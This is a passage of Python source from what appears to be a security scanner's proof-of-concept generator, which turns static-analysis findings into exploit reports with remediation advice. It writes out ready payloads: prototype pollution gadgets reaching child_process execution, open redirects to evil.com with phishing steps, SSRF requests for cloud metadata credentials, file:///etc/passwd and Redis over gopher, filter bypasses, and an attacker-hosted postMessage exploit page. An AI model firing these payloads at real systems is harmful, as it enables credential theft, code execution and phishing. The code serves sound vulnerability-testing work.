                "1. Search for this exact value in your source files",
                f"2. Identify service (AWS/Stripe/etc.) from {secret_type}",
                "3. Test credential validity (use read-only test if possible)",
                "4. Report to security team for rotation"
            ],
            "prerequisites": [
                "Static analysis completed (evidence above)",
                "No manual access needed for initial finding"
            ],
            "impact": f"Hardcoded {secret_type} exposed in client-side JavaScript. Attacker can extract and use credential to access backend services, escalate privileges, or exfiltrate data.",
            "remediation": f"""1. **Immediate rotation**: Rotate `{key_name}` immediately (already compromised)
2. **Remove from code**: Delete all hardcoded secrets from repository
3. **Use secure storage**: Secrets belong server-side only (env vars, vaults)
4. **Client-side tokens**: If client needs credentials, use short-lived JWT or similar
5. **Secret scanning**: Implement GitGuardian/TruffleHog to prevent future leaks
6. **Git history**: Scrub secret from all commits using git-filter-repo"""
        }
    
    def _gen_prototype(self, finding: Finding, url: str) -> Dict[str, Any]:
        """Generate gadget-aware prototype pollution PoC derived from analysis metadata."""
        meta = finding.metadata or {}
        merge_fn = meta.get('merge_function', 'unknown')
        vector = meta.get('pollution_vector', '__proto__')
        user_src = meta.get('user_input_source', 'unknown')
        has_filter = meta.get('has_key_filter', False)

        # Build vector-specific payload path
        if vector == 'constructor.prototype':
            payload_base = '{"constructor":{"prototype":{"PROP":true}}}'
            vector_desc = '`constructor.prototype` path (bypasses naive `__proto__` filters)'
        elif vector == 'constructor':
            payload_base = '{"constructor":{"prototype":{"PROP":true}}}'
            vector_desc = '`constructor` path'
        else:  # __proto__ (default/most common)
            payload_base = '{"__proto__":{"PROP":true}}'
            vector_desc = '`__proto__` path (most common vector)'

        # Build gadget-specific payloads based on context
        code_snippet = (finding.location.code_snippet or '') if finding.location else ''
        snippet_lower = code_snippet.lower()

        gadget_payloads = []
        gadget_type = 'generic'

        # Detect likely gadget from code context
        if any(kw in snippet_lower for kw in ('child_process', 'exec', 'spawn', 'shell')):
            gadget_type = 'rce'
            gadget_payloads = [
                payload_base.replace('"PROP":true', '"shell":true,"NODE_OPTIONS":"--require /proc/self/environ"'),
                payload_base.replace('"PROP":true', '"shell":"/bin/sh","argv0":"node"'),
            ]
        elif any(kw in snippet_lower for kw in ('isadmin', 'isauth', 'role', 'permission', 'authorized')):
            gadget_type = 'auth_bypass'
            # Try to extract actual property name from code
            import re as _re
            auth_props = _re.findall(r'(is[A-Z]\w+|role|permission|authorized|isAdmin)', code_snippet)
            prop_name = auth_props[0] if auth_props else 'isAdmin'
            gadget_payloads = [
                payload_base.replace('PROP', prop_name),
            ]
        elif any(kw in snippet_lower for kw in ('template', 'render', 'handlebars', 'ejs', 'pug')):
            gadget_type = 'template_rce'
            gadget_payloads = [
                payload_base.replace('"PROP":true', '"type":"Program","body":[{"type":"MustacheStatement"}]'),
                payload_base.replace('"PROP":true', '"client":true,"escapeExpression":"process.mainModule.require(\'child_process\').execSync(\'id\')"'),
            ]
        elif any(kw in snippet_lower for kw in ('status', 'statuscode', 'code')):
            gadget_type = 'dos'
            gadget_payloads = [
                payload_base.replace('"PROP":true', '"statusCode":500'),
                payload_base.replace('"PROP":true', '"toString":"throw new Error()"'),
            ]
        else:
            # Generic: auth bypass + DoS + detection payload
            gadget_payloads = [
                payload_base.replace('PROP', 'isAdmin'),
                payload_base.replace('"PROP":true', '"polluted":"__PP_TEST__"'),
            ]

        primary_payload = gadget_payloads[0]

        # Build merge-function-specific steps
        merge_step = f"Vulnerable merge function: `{merge_fn}` (identified from AST analysis)"
        if merge_fn == 'unknown':
            merge_step = "Merge function: unknown — look for deep merge/extend/assign in surrounding code"

        input_step = f"User input enters via: `{user_src}`" if user_src != 'unknown' else "User input source: not confirmed — verify manually"

        bypass_note = ""
        if has_filter:
            bypass_note = "\n> **Note**: Key filtering detected. Try `constructor.prototype` vector or Unicode bypass (`__pro\\u0074o__`)."

        return {
            "payload": primary_payload,
            "alternative_payloads": gadget_payloads[1:] if len(gadget_payloads) > 1 else [],
            "exploit_model": {
                "vector": vector,
                "merge_function": merge_fn,
                "gadget_type": gadget_type,
                "user_input": user_src,
                "has_key_filter": has_filter,
            },
            "steps": [
                f"1. {merge_step}",
                f"2. Pollution vector: {vector_desc}",
                f"3. {input_step}",
                f"4. Gadget type: **{gadget_type}** — payload targets this attack class",
                f"5. Send payload: `{primary_payload}`",
                f"6. Verify pollution: Open browser console → `({{}}).{self._extract_property_name(gadget_payloads[0])}` should return truthy",
                f"7. Escalate: {self._pp_escalation_guide(gadget_type)}",
            ],
            "prerequisites": [
                f"Merge function `{merge_fn}` processes user-controlled JSON" if merge_fn != 'unknown' else "Endpoint accepting and processing JSON with recursive merge",
                f"Input source: `{user_src}`" if user_src != 'unknown' else "User-controllable input reaching the merge function",
                "No server-side key filtering for prototype keys" if not has_filter else "Key filter bypass required (see alternative payloads)",
            ],
            "impact": f"Prototype pollution via `{merge_fn}` using {vector_desc}. "
                      f"Gadget class: **{gadget_type}**. "
                      f"{'RCE possible through child_process gadget.' if gadget_type == 'rce' else ''}"
                      f"{'Authentication bypass by injecting privilege properties.' if gadget_type == 'auth_bypass' else ''}"
                      f"{'Template engine RCE through prototype-injected helpers.' if gadget_type == 'template_rce' else ''}"
                      f"{'Denial of Service through prototype corruption.' if gadget_type == 'dos' else ''}"
                      f"{'Potential auth bypass, DoS, or RCE depending on downstream usage.' if gadget_type == 'generic' else ''}"
                      + bypass_note,
            "remediation": f"""1. **Filter dangerous keys**: Reject `__proto__`, `constructor`, `prototype` in `{merge_fn}` input
2. **Use `Object.create(null)`**: Create objects without prototype chain for merge targets
3. **Update `{merge_fn}`**: {'Upgrade lodash to ≥4.17.21' if 'lodash' in merge_fn else 'Ensure library version is patched'}
4. **Freeze prototype**: `Object.freeze(Object.prototype)` prevents runtime modification
5. **Use Map instead of Object**: Map doesn't have prototype chain pollution risk"""
        }

    def _pp_escalation_guide(self, gadget_type: str) -> str:
        """Return escalation guidance based on gadget type."""
        guides = {
            'rce': 'Confirm code execution via `require("child_process").execSync("id")` through polluted shell options',
            'auth_bypass': 'Verify privilege escalation by checking if `{}.isAdmin` returns `true` after pollution',
            'template_rce': 'Trigger template render to execute polluted helper functions',
            'dos': 'Verify application crash or error state from corrupted prototype methods',
            'generic': 'Test for auth bypass (`{}.isAdmin`), then DoS (`{}.toString`), then RCE (shell gadgets)',
        }
        return guides.get(gadget_type, guides['generic'])
    
    def _gen_redirect(self, finding: Finding, url: str) -> Dict[str, Any]:
        """Generate parameter-aware open redirect PoC."""
        # Extract actual redirect parameter from analysis
        redirect_param = RedirectParameterExtractor.extract_param(finding)
        
        # Check if validation bypass is needed (from metadata)
        validation_type = finding.metadata.get("validation", "none")
        
        # Build context-aware payloads
        payloads = []
        if validation_type == "domain_check":
            # Bypass domain validation
            payloads = [
                f"{url}?{redirect_param}=//evil.com",  # Protocol-relative
                f"{url}?{redirect_param}=https://evil.com@trusted.com",  # @ bypass
                f"{url}?{redirect_param}=https://trusted.com.evil.com",  # Subdomain
            ]
        elif validation_type == "startswith_check":
            payloads = [
                f"{url}?{redirect_param}=/\\evil.com",  # Backslash bypass
                f"{url}?{redirect_param}=https://trusted.com%252f@evil.com",  # Double encode
            ]
        else:
            # No validation - direct
            payloads = [
                f"{url}?{redirect_param}=https://evil.com",
                f"{url}?{redirect_param}=//evil.com",
            ]
        
        primary_payload = payloads[0]
        
        return {
            "payload": primary_payload,
            "alternative_payloads": payloads[1:] if len(payloads) > 1 else [],
            "exploit_model": {
                "parameter": redirect_param,
                "validation": validation_type,
                "bypass_required": validation_type != "none",
            },
            "steps": [
                f"1. Identified redirect parameter: `{redirect_param}` (derived from analysis)",
                f"2. Validation type: {validation_type}",
                f"3. Craft bypass payload: {primary_payload}",
                "4. Send to victim via phishing",
                "5. Victim redirected to attacker-controlled domain"
            ],
            "prerequisites": [
                f"Redirect parameter: `{redirect_param}` (not hardcoded)",
                "Victim clicking malicious link",
                "Attacker hosting phishing page at destination"
            ],
            "impact": f"Attackers can redirect users to phishing pages via `{redirect_param}` parameter. Validation: {validation_type}. Users trust the initial domain and don't notice the redirect.",
            "remediation": f"""1. **Whitelist destinations**: Only allow redirects to known domains
2. **Validate parameter**: Reject `{redirect_param}` values with external domains
3. **Use indirect references**: Map `{redirect_param}` to server-side whitelist (e.g., redirect=1 → /dashboard)
4. **Show interstitial**: Warn users before external redirects
5. **Remove URL parameter**: Use POST-based redirects or session-based flow"""
        }
    
    def _gen_ssrf(self, finding: Finding, url: str) -> Dict[str, Any]:
        """Generate parameter-aware, cloud-specific SSRF PoC derived from analysis metadata."""
        meta = finding.metadata or {}
        url_param = meta.get('url_param', 'url')
        fetch_fn = meta.get('fetch_function', 'unknown')
        validation = meta.get('validation_type', 'none')
        url_source = meta.get('url_source', 'unknown')
        pattern_type = meta.get('pattern_type', 'unknown')
        internal_endpoints = meta.get('internal_endpoints', [])
        
        # Get confidence from finding
        confidence = getattr(finding, 'confidence', 100)
        
        # Build low-confidence warning if needed
        low_confidence_warning = ""
        if confidence < 50:
            low_confidence_warning = (
                "\n\n⚠️ **LOW CONFIDENCE WARNING** ⚠️\n"
                f"This finding has {confidence}% confidence. Common false positive causes:\n"
                "- **Client-side code**: `new URL()` in browser/React doesn't cause SSRF\n"
                "- **URL parsing only**: URL construction without network requests is safe\n"
                "- **Validation present**: Security controls may prevent exploitation\n\n"
                "**Before testing**: Verify this is server-side code that makes HTTP requests.\n"
            )
        elif pattern_type == 'url_construction':
            low_confidence_warning = (
                "\n\n📋 **REVIEW REQUIRED**\n"
                "This is URL construction only. SSRF requires:\n"
                "1. Server-side execution (Node.js, not browser)\n"
                "2. URL used in network requests (fetch, axios, http.request)\n"
                "3. No validation/whitelisting\n\n"
            )

        # Cloud metadata payloads per provider
        cloud_payloads = {
            'aws': {
                'url': 'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
                'header': None,
                'desc': 'AWS EC2 instance metadata (IAM credentials)',
            },
            'gcp': {
                'url': 'http://metadata.google.internal/computeMetadata/v1/',
                'header': 'Metadata-Flavor: Google',
                'desc': 'GCP Compute Engine metadata (requires Metadata-Flavor header)',
            },
            'azure': {
                'url': 'http://169.254.169.254/metadata/instance?api-version=2021-02-01',
                'header': 'Metadata: true',
                'desc': 'Azure Instance Metadata Service',
            },
        }

        # Localhost/internal service scan payloads (HIGH PRIORITY)
        localhost_payloads = [
            'http://localhost/',
            'http://127.0.0.1/',
            'http://127.0.0.1:8080/admin',
            'http://localhost:3000/',
            'http://localhost:9200/_cat/indices',  # Elasticsearch
            'http://127.0.0.1:6379/',              # Redis
            'http://0.0.0.0:8080/',
        ]

        # PRIORITIZED PAYLOAD ORDERING:
        # 1. Internal endpoints found in code (actual app targets)
        # 2. Localhost/127.0.0.1 (most common internal access)
        # 3. Cloud metadata (AWS/GCP/Azure)
        # 4. Validation bypasses if needed
        
        prioritized_targets = []
        
        # Priority 1: Internal endpoints discovered in the code
        if internal_endpoints:
            prioritized_targets.extend(internal_endpoints[:2])  # Top 2 found endpoints
        
        # Priority 2: Localhost (always try this)
        prioritized_targets.extend([
            'http://localhost/',
            'http://127.0.0.1/',
        ])
        
        # Priority 3: Cloud metadata (AWS most common)
        prioritized_targets.append(cloud_payloads['aws']['url'])
        
        # Build validation-bypass-aware payloads
        if validation == 'allowlist':
            # Try to bypass with @ or encoding
            bypass_payloads = [
                f'{url}?{url_param}={prioritized_targets[0]}',  # Try first target directly (might work)
                f'{url}?{url_param}=http://allowed-domain.com@127.0.0.1/',
                f'{url}?{url_param}=http://allowed-domain.com%2523@{prioritized_targets[0].replace("http://", "")}',
            ]
            bypass_note = 'Allowlist detected — trying direct + @ symbol + double-encoding bypasses'
        elif validation == 'domain_check':
            bypass_payloads = [
                f'{url}?{url_param}=http://127.0.0.1.nip.io/',              # DNS rebinding
                f'{url}?{url_param}=http://0x7f000001/',                    # Hex IP
                f'{url}?{url_param}=http://localhost.localhost/',           # Subdomain trick
            ]
            bypass_note = 'Domain validation detected — try DNS rebinding (nip.io), hex/decimal IP encoding'
        elif validation == 'scheme_check':
            bypass_payloads = [
                f'{url}?{url_param}=gopher://127.0.0.1:6379/_INFO',         # Gopher
                f'{url}?{url_param}=file:///etc/passwd',                    # File protocol
            ]
            bypass_note = 'Scheme validation detected — try gopher://, file:// protocols'
        elif validation == 'ip_filter':
            bypass_payloads = [
                f'{url}?{url_param}=http://0x7f000001/',                    # Hex
                f'{url}?{url_param}=http://127.1/',                         # Abbreviated
                f'{url}?{url_param}=http://[::1]/',                         # IPv6 loopback
            ]
            bypass_note = 'IP filtering detected — try hex/octal IP, IPv6, or DNS rebinding'
        else:
            # No validation — use prioritized targets directly
            bypass_payloads = [f'{url}?{url_param}={target}' for target in prioritized_targets[:3]]
            bypass_note = 'No URL validation detected — direct internal access possible'

        primary_payload = bypass_payloads[0]

        # Build testing strategy note
        internal_note = ''
        if internal_endpoints:
            internal_note = f"\n\n**Internal endpoints found in code** (test these first):\n" + '\n'.join(f"   - `{ep}`" for ep in internal_endpoints[:3])

        # Cloud-specific steps (only if no internal endpoints found)
        cloud_steps = []
        if not internal_endpoints:
            for provider, info in cloud_payloads.items():
                header_note = f" (add header: `{info['header']}`)" if info['header'] else ''
                cloud_steps.append(f"   - **{provider.upper()}**: `{info['url']}`{header_note}")

        return {
            "payload": primary_payload,
            "alternative_payloads": bypass_payloads[1:3],  # Limit to 2 alternatives
            "cloud_payloads": cloud_payloads,
            "internal_endpoints": internal_endpoints,
            "localhost_payloads": localhost_payloads,
            "exploit_model": {
                "url_param": url_param,
                "fetch_function": fetch_fn,
                "validation_type": validation,
                "url_source": url_source,
            },
            "steps": [
                f"1. Identified URL parameter: `{url_param}` (derived from analysis of `{fetch_fn}` call)",
                f"2. User input flows from: `{url_source}`",
                f"3. Validation type: **{validation}** — {bypass_note}",
                f"4. **Testing strategy**: Try 1-2 payloads, stop on first successful response",
                f"5. Primary payload (test first): `{primary_payload}`",
            ] + (
                [f"6. **Internal endpoints found** (highest priority):"] + [f"   - `{ep}`" for ep in internal_endpoints[:2]]
                if internal_endpoints else []
            ) + [
                f"{6 if not internal_endpoints else 6 + len(internal_endpoints[:2]) + 1}. Localhost/127.0.0.1: `http://localhost/` or `http://127.0.0.1/`",
            ] + (
                cloud_steps if not internal_endpoints else [f"{7 + len(internal_endpoints[:2])}. Cloud metadata (if localhost fails): AWS `{cloud_payloads['aws']['url']}`"]
            ) + [
                f"{8 if internal_endpoints else 7}. **Stop testing** after first 200 OK response with sensitive data",
                f"{9 if internal_endpoints else 8}. If all direct payloads blocked, try bypass techniques from alternatives",
            ],
            "prerequisites": [
                f"Server-side `{fetch_fn}` call with user-controlled `{url_param}` parameter" if fetch_fn != 'unknown' else f"Server-side URL fetching with user-controlled `{url_param}` parameter",
                f"Validation: {validation}" + (f" (bypass required)" if validation != 'none' else " (none detected)"),
                f"Input source: `{url_source}`" if url_source != 'unknown' else "User-controllable URL input",
                f"**Test only 1-2 payloads** — efficient exploitation, stop on success" + (f" (use found endpoints: {internal_endpoints[0]})" if internal_endpoints else " (try localhost first)"),
            ],
            "impact": low_confidence_warning + f"SSRF via `{fetch_fn}({url_param})` — "
                      f"{'**CRITICAL**: Headless browser SSRF can read internal pages and execute JavaScript. ' if pattern_type == 'headless_ssrf' else ''}"
                      f"{'**CRITICAL**: PDF generation SSRF can exfiltrate internal data via rendered output. ' if pattern_type == 'pdf_ssrf' else ''}"
                      f"Can expose internal services, cloud metadata (AWS/GCP/Azure credentials), "
                      f"and enable pivoting to attack internal infrastructure. "
                      f"Validation: {validation}. "
                      + (f"**{len(internal_endpoints)} internal endpoint(s) found in code** — use these as primary targets." if internal_endpoints else "**No internal endpoints found** — test localhost then cloud metadata.") 
                      + internal_note,
            "remediation": f"""1. **Whitelist URLs**: Only allow `{url_param}` to reach specific approved domains
2. **Block internal IPs**: Deny 127.0.0.0/8, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 169.254.0.0/16, ::1
3. **Validate scheme**: Only allow `http://` and `https://` for `{url_param}`
4. **Disable redirects**: Don't follow HTTP redirects in `{fetch_fn}` calls
5. **DNS resolution check**: Resolve hostname BEFORE request, verify it's not internal
6. **Network segmentation**: Isolate web servers from cloud metadata and internal services"""
        }
    
    def _gen_postmessage(self, finding: Finding, url: str) -> Dict[str, Any]:
        """Generate handler-aware postMessage PoC derived from analysis metadata."""
        meta = finding.metadata or {}
        handler_actions = meta.get('handler_actions', [])
        message_format = meta.get('message_format', 'unknown')
        origin_check = meta.get('origin_check_type', 'none')
        sinks = meta.get('sinks', [])
        dangerous_ops = meta.get('dangerous_operations', [])
        event_param = meta.get('event_param_name', 'event')
        handler_code = meta.get('handler_code', '')

        # Build message payload based on actual handler format
        if message_format == 'json_object' and handler_actions:
            # Handler dispatches on known action — target the most dangerous one
            dangerous_action = self._pick_most_dangerous_action(handler_actions, dangerous_ops)
            msg_payload = self._build_json_message(dangerous_action, dangerous_ops)
            format_desc = f'JSON object with action dispatch on: `{dangerous_action}`'
        elif message_format == 'json_object':
            # JSON format but no specific actions detected
            msg_payload = '{"data": "<img src=x onerror=alert(document.domain)>"}'
            format_desc = 'JSON object (no specific actions detected)'
        elif message_format == 'string':
            # String format — likely used directly in sink
            if any('eval' in op for op in dangerous_ops):
                msg_payload = 'alert(document.domain)'
            elif any('innerHTML' in op or 'outerHTML' in op for op in dangerous_ops):
                msg_payload = '<img src=x onerror=alert(document.domain)>'
            elif any('location' in op for op in dangerous_ops):
                msg_payload = 'javascript:alert(document.domain)'
            else:
                msg_payload = '<img src=x onerror=alert(document.domain)>'
            format_desc = f'String (used directly in sink: `{", ".join(dangerous_ops) or "unknown"}`)'  
        else:
            # Unknown format — provide both variants
            msg_payload = '{"action":"xss","data":"<img src=x onerror=alert(document.domain)>"}'
            format_desc = 'Unknown — try both JSON and string payloads'

        # Build origin bypass if needed
        origin_section = ""
        attacker_origin = "https://attacker.com"
        if origin_check == 'strict':
            origin_section = "\n> **Note**: Strict origin check detected (`===` comparison). Exploitation requires same-origin context or finding an origin check bypass."
        elif origin_check == 'weak':
            origin_section = "\n> **Note**: Weak origin check detected (`.includes()` or `.indexOf()`). Host attack page on a domain containing the trusted string (e.g., `trusted-domain.attacker.com`)."
            attacker_origin = "https://trusted-domain.attacker.com"
        # 'none' — no bypass needed

        # Build the exploit HTML
        # Properly escape the message payload for JS string context
        js_msg = msg_payload.replace('\\', '\\\\').replace("'", "\\'")
        exploit_html = f"""<!-- PostMessage Exploit PoC -->
<!-- Host this on: {attacker_origin} -->
<html>
<body>
<h3>PostMessage PoC — Target: {url}</h3>
<iframe id="target" src="{url}" style="width:800px;height:600px;"></iframe>
<script>
var iframe = document.getElementById('target');
iframe.onload = function() {{
  // Message format: {format_desc}
  var payload = {self._js_payload_literal(msg_payload)};
  iframe.contentWindow.postMessage(payload, '*');
  console.log('Sent payload:', payload);
}};
</script>
</body>
</html>"""

        # Build handler-aware steps
        steps = [
            f"1. Handler uses `{event_param}` parameter, dispatches on: `{', '.join(handler_actions) if handler_actions else 'all messages'}`",
            f"2. Message format: **{message_format}** — {format_desc}",
            f"3. Origin check: **{origin_check}**{' — no validation, any origin accepted' if origin_check == 'none' else ''}",
            f"4. Dangerous sinks found: `{', '.join(sinks)}`" if sinks else "4. No specific dangerous sinks confirmed — handler processes messages without reaching known sinks",
            f"5. Host exploit HTML on {attacker_origin}",
            f"6. Victim visits attacker page → iframe loads target → postMessage sent",
            f"7. Payload triggers: `{', '.join(dangerous_ops)}`" if dangerous_ops else "7. Verify message processing in target application",
        ]

        # Actions-specific exploitation guidance
        if handler_actions:
            steps.append(f"8. Alternative actions to try: {', '.join(f'`{a}`' for a in handler_actions)}")

        return {
            "payload": exploit_html,
            "message_payload": msg_payload,
            "alternative_payloads": self._build_alternative_pm_payloads(handler_actions, dangerous_ops, message_format),
            "exploit_model": {
                "handler_actions": handler_actions,
                "message_format": message_format,
                "origin_check_type": origin_check,
                "event_param": event_param,
                "dangerous_sinks": sinks,
                "dangerous_operations": dangerous_ops,
            },
            "steps": steps,
            "prerequisites": [
                f"Target page at `{url}` accepts postMessage with origin check: **{origin_check}**",
                f"Handler expects {message_format} format" + (f" with actions: `{', '.join(handler_actions)}`" if handler_actions else ''),
                f"Victim visits attacker-controlled page at `{attacker_origin}`" + (' (weak origin bypass domain)' if origin_check == 'weak' else ''),
                "Target page allows framing (no X-Frame-Options or CSP frame-ancestors)" ,
            ],
            "impact": f"PostMessage handler processes messages without {'origin validation' if origin_check == 'none' else 'strong origin validation'}. "
                      f"{'Data flows to dangerous sinks: ' + ', '.join(sinks) + '. ' if sinks else ''}"
                      f"{'XSS via ' + ', '.join(dangerous_ops) + '. ' if dangerous_ops else ''}"
                      f"Attacker can send crafted messages to trigger unauthorized actions"
                      f"{', data exfiltration, or code execution' if any('eval' in op or 'innerHTML' in op for op in dangerous_ops) else '.'}" 
                      + origin_section,
            "remediation": f"""1. **Validate origin**: `if ({event_param}.origin !== 'https://trusted-domain.com') return;`
2. **Strict equality**: Use `===` not `.includes()` or `.indexOf()` for origin check
3. **Validate message format**: Strictly validate `{event_param}.data` structure and allowed action types
4. **Minimize handler scope**: Only expose necessary actions via postMessage{chr(10) + '5. **Allowed actions**: Whitelist only: `' + ', '.join(handler_actions) + '`' if handler_actions else ''}
{('6' if handler_actions else '5')}. **Avoid dangerous sinks**: Don't pass `{event_param}.data` to {', '.join(sinks) if sinks else 'eval/innerHTML/location'} without sanitization"""
        }

    def _pick_most_dangerous_action(self, actions: List[str], dangerous_ops: List[str]) -> str:
        """Pick the most dangerous action from handler's action list."""
        # Priority keywords indicating dangerous actions
        danger_keywords = ['redirect', 'navigate', 'eval', 'exec', 'html', 'script', 'config', 'update', 'set', 'admin']
        for keyword in danger_keywords:
            for action in actions:
                if keyword in action.lower():
                    return action
        return actions[0] if actions else 'unknown'

    def _build_json_message(self, action: str, dangerous_ops: List[str]) -> str:
        """Build a JSON message targeting the specific action and sink."""
        action_lower = action.lower()

        if any(kw in action_lower for kw in ('redirect', 'navigate', 'goto', 'url', 'link')):
            return f'{{"action":"{action}","url":"https://evil.com"}}'
        elif any(kw in action_lower for kw in ('html', 'render', 'content', 'template')):
            return f'{{"action":"{action}","data":"<img src=x onerror=alert(document.domain)>"}}'
        elif any(kw in action_lower for kw in ('eval', 'exec', 'run', 'code', 'script')):
            return f'{{"action":"{action}","code":"alert(document.domain)"}}'
        elif any(kw in action_lower for kw in ('config', 'set', 'update', 'option')):
            return f'{{"action":"{action}","key":"adminMode","value":true}}'
        else:
            # Generic: try XSS payload in data field
            return f'{{"action":"{action}","data":"<img src=x onerror=alert(document.domain)>"}}'

    def _build_alternative_pm_payloads(self, actions: List[str], dangerous_ops: List[str], fmt: str) -> List[str]:
        """Build alternative message payloads for different attack vectors."""
        alts = []
        if fmt in ('json_object', 'unknown'):
            for action in actions[:3]:  # limit to 3 alternatives
                alts.append(self._build_json_message(action, dangerous_ops))
        # Always include a string variant as fallback
        alts.append('<img src=x onerror=alert(document.domain)>')
        alts.append('javascript:alert(document.domain)')
        return alts

    def _js_payload_literal(self, payload: str) -> str:
        """Convert a payload string to a JS literal (string or parsed JSON)."""
        if payload.startswith('{') and payload.endswith('}'):
            # JSON object — use JSON.parse for clean delivery
            escaped = payload.replace('\\', '\\\\').replace("'", "\\'")
            return f"JSON.parse('{escaped}')"
        else:
            # String literal
            escaped = payload.replace('\\', '\\\\').replace("'", "\\'")
            return f"'{escaped}'"
    
    def _gen_generic(self, finding: Finding, url: str) -> Dict[str, Any]:
        """Generic fallback - links to evidence instead of vague 'manual testing'."""
        vuln_type = finding.vulnerability_type.value
        
        # Extract evidence chain from metadata
        evidence_chain = finding.metadata.get("evidence_chain", [])
        data_flow = finding.metadata.get("data_flow", [])
        
        evidence_summary = []
        if evidence_chain:
            evidence_summary.append("**Evidence Chain:**")
            for i, evidence in enumerate(evidence_chain, 1):
                evidence_summary.append(f"  {i}. {evidence}")
        
        if data_flow:
            evidence_summary.append("**Data Flow:**")
            evidence_summary.append(f"  {' → '.join(data_flow)}")
        
        # Link to finding metadata
        return {
            "payload": "No automated PoC available — see evidence chain below",
            "evidence": {
                "vulnerability_type": vuln_type,
                "evidence_chain": evidence_chain,
                "data_flow": data_flow,
                "metadata": finding.metadata,
                "location": finding.location.to_dict() if finding.location else None,
            },
            "steps": evidence_summary if evidence_summary else [
                f"Vulnerability type: {vuln_type}",
                "Review code location and metadata for exploitation path",
                "Evidence captured during static analysis"
            ],
            "prerequisites": [
                "Review evidence chain above",
                f"Code location: {finding.location.file_path if finding.location else 'N/A'}",
                "Manual verification may be needed"
            ],
            "impact": finding.description or f"Impact depends on {vuln_type} context. Review evidence for specifics.",
            "remediation": finding.remediation or "Apply security best practices based on vulnerability type and evidence."
        }
    
    def _format_list(self, items: List[str]) -> str:
        return "\n".join(f"- {item}" for item in items)
    
    def _format_numbered_list(self, items: List[str]) -> str:
        return "\n".join(f"{i}. {item}" for i, item in enumerate(items, 1))
